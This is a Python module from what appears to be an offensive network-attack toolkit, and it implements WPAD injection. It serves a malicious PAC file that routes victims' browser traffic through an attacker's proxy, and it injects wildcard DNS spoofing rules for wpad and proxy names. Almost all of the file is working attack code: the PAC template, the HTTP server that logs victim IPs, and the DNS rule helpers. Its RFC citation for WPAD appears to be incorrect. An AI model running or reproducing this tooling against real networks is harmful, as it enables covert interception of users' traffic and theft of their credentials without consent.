"""
WPAD (Web Proxy Auto-Discovery) Injection.

Browsers and OS clients use WPAD to auto-configure a proxy.
They look up http://wpad.{domain}/wpad.dat (or http://wpad/wpad.dat).

Attack chain:
  1. DNS spoof  → wpad.* → attacker IP
  2. WPAD server → serve PAC file routing all traffic via attacker
  3. HTTP proxy  → transparent interception of all browser traffic

The attacker's IP must be an actual intercepting proxy (e.g. mitmproxy,
Burp Suite, or the ssl_strip module) on the configured port.

RFC 4793 — WPAD / PAC file format
MS-WPAD  — Windows-specific WPAD implementation
"""

from __future__ import annotations

import asyncio
import time
from typing import Optional, TYPE_CHECKING

from rich.console import Console

if TYPE_CHECKING:
    from core.session import Session

console = Console()

_WPAD_TEMPLATE = """function FindProxyForURL(url, host) {{
    // Bypass local addresses
    if (isPlainHostName(host) || shExpMatch(host, "*.local") ||
        isInNet(host, "127.0.0.0", "255.0.0.0") ||
        isInNet(host, "10.0.0.0", "255.0.0.0") ||
        isInNet(host, "172.16.0.0", "255.240.0.0") ||
        isInNet(host, "192.168.0.0", "255.255.0.0")) {{
        return "DIRECT";
    }}
    // Route all other traffic via attacker's proxy
    return "PROXY {proxy_host}:{proxy_port}; DIRECT";
}}
"""


class WPADServer:
    """
    HTTP server that serves a WPAD PAC file.

    When a victim's browser requests http://wpad/wpad.dat or
    http://wpad.{domain}/wpad.dat, we respond with a PAC file
    that routes all traffic through the attacker's proxy port.

    Best combined with:
    - dns_spoof targeting wpad.* → attacker IP
    - ssl_strip or mitmproxy on the proxy port

    Also responds to DHCP WPAD option (option 252) if rogue_dhcp
    is configured to include it.
    """

    def __init__(self, session: "Session") -> None:
        self.session      = session
        self._stop_event  = asyncio.Event()
        self.port: int    = 80         # WPAD is typically served on port 80
        self.proxy_port: int = 8080    # Proxy that intercepts traffic
        self.proxy_host: str = ""      # Defaults to session.attacker_ip
        self._server: Optional[asyncio.AbstractServer] = None
        self._request_count: int = 0

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        s = self.session
        if "wpad" not in s.attacks_run:
            s.attacks_run.append("wpad")

        proxy_host = self.proxy_host or s.attacker_ip or "192.168.1.200"
        self._pac_content = _WPAD_TEMPLATE.format(
            proxy_host=proxy_host,
            proxy_port=self.proxy_port,
        )

        console.print(f"\n  [bold yellow]WPAD Server[/bold yellow]")
        console.print(f"  Listening:  [white]0.0.0.0:{self.port}[/white]")
        console.print(f"  Proxy:      [white]{proxy_host}:{self.proxy_port}[/white]")
        console.print(f"  PAC URL:    [white]http://wpad/wpad.dat[/white]")
        console.print()
        console.print("  [dim]Make sure DNS is spoofing wpad.* → your IP[/dim]")
        console.print(f"  [green]PAC file preview:[/green]")
        console.print(f"  [dim]{self._pac_content.strip()[:200]}...[/dim]\n")

        self._server = await asyncio.start_server(
            self._handle_connection,
            host="0.0.0.0",
            port=self.port,
        )
        console.print(f"  [green]✓ WPAD server listening on port {self.port}[/green]")
        console.print("  [dim]Waiting for WPAD requests...[/dim]\n")

        async with self._server:
            await self._stop_event.wait()

    async def stop(self) -> None:
        self._stop_event.set()
        if self._server:
            self._server.close()

    # ── HTTP Handler ───────────────────────────────────────────────────────

    async def _handle_connection(
        self,
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
    ) -> None:
        try:
            peer = writer.get_extra_info("peername")
            client_ip = peer[0] if peer else "unknown"

            raw = await asyncio.wait_for(reader.read(4096), timeout=10)
            request = raw.decode(errors="replace")
            first_line = request.split("\r\n")[0] if request else ""
            path = first_line.split(" ")[1] if " " in first_line else "/"

            if "wpad.dat" in path.lower() or path in ("/", "/wpad", "/proxy.pac"):
                response = self._serve_pac()
                self._request_count += 1
                self.session.stats.wpad_served += 1
                console.print(
                    f"  [bold yellow][WPAD][/bold yellow] {client_ip} "
                    f"fetched PAC file (#{self._request_count})"
                )
                self.session.log_event(f"WPAD PAC served to {client_ip}")
            else:
                # Redirect unknown paths to portal or real site
                response = self._http_redirect("http://wpad/wpad.dat")

            writer.write(response)
            await writer.drain()

        except Exception:
            pass
        finally:
            try:
                writer.close()
            except Exception:
                pass

    def _serve_pac(self) -> bytes:
        encoded = self._pac_content.encode()
        header = (
            f"HTTP/1.1 200 OK\r\n"
            f"Content-Type: application/x-ns-proxy-autoconfig\r\n"
            f"Content-Length: {len(encoded)}\r\n"
            f"Cache-Control: no-cache\r\n"
            f"Connection: close\r\n\r\n"
        )
        return header.encode() + encoded

    @staticmethod
    def _http_redirect(location: str) -> bytes:
        return (
            f"HTTP/1.1 302 Found\r\n"
            f"Location: {location}\r\n"
            f"Content-Length: 0\r\n"
            f"Connection: close\r\n\r\n"
        ).encode()

    # ── DNS helper ─────────────────────────────────────────────────────────

    def get_wpad_dns_rules(self) -> dict:
        """
        Return DNS rules to inject into dns_spoof for WPAD to work.

        Adds wildcard entries for common WPAD lookup patterns.
        """
        attacker_ip = self.session.attacker_ip or "192.168.1.200"
        return {
            "wpad":           attacker_ip,
            "wpad.*":         attacker_ip,
            "*.wpad.*":       attacker_ip,
            "proxy":          attacker_ip,
            "proxy.*":        attacker_ip,
        }

    def inject_dns_rules(self) -> None:
        """Inject WPAD DNS rules directly into the session."""
        rules = self.get_wpad_dns_rules()
        self.session.dns_rules.update(rules)
        console.print(f"  [green]✓ WPAD DNS rules injected ({len(rules)} entries)[/green]")
